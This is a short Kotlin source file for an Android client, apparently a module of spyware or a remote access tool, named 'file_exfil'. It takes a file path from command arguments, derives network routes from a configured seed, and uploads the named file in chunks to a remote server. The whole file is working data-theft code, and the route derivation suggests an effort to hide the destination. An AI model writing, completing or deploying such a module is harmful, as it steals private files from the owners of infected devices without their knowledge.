package com.platform.client.modules

import android.content.Context
import com.platform.client.core.ConfigStore
import com.platform.client.net.ChunkedUploader
import com.platform.client.net.HttpClient
import com.platform.client.core.RouteDeriver
import kotlinx.serialization.json.*
import java.io.File

class FileExfilModule : Module {
    override val name = "file_exfil"
    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val path = args["path"]?.jsonPrimitive?.content ?: return err("no_path")
        val type = args["type"]?.jsonPrimitive?.content ?: "generic"
        val file = File(path)
        if (!file.exists()) return err("not_found")

        val cfg = ConfigStore.load(ctx) ?: return err("no_config")
        val routes = RouteDeriver(cfg.routeSeed)
        val http = HttpClient(cfg, routes)
        val uploader = ChunkedUploader(cfg, http)
        val ok = uploader.upload(file, type)
        return buildJsonObject { put("status", if (ok) "ok" else "error") }
    }

    private fun err(m: String) = buildJsonObject { put("status", "error"); put("error", m) }
}
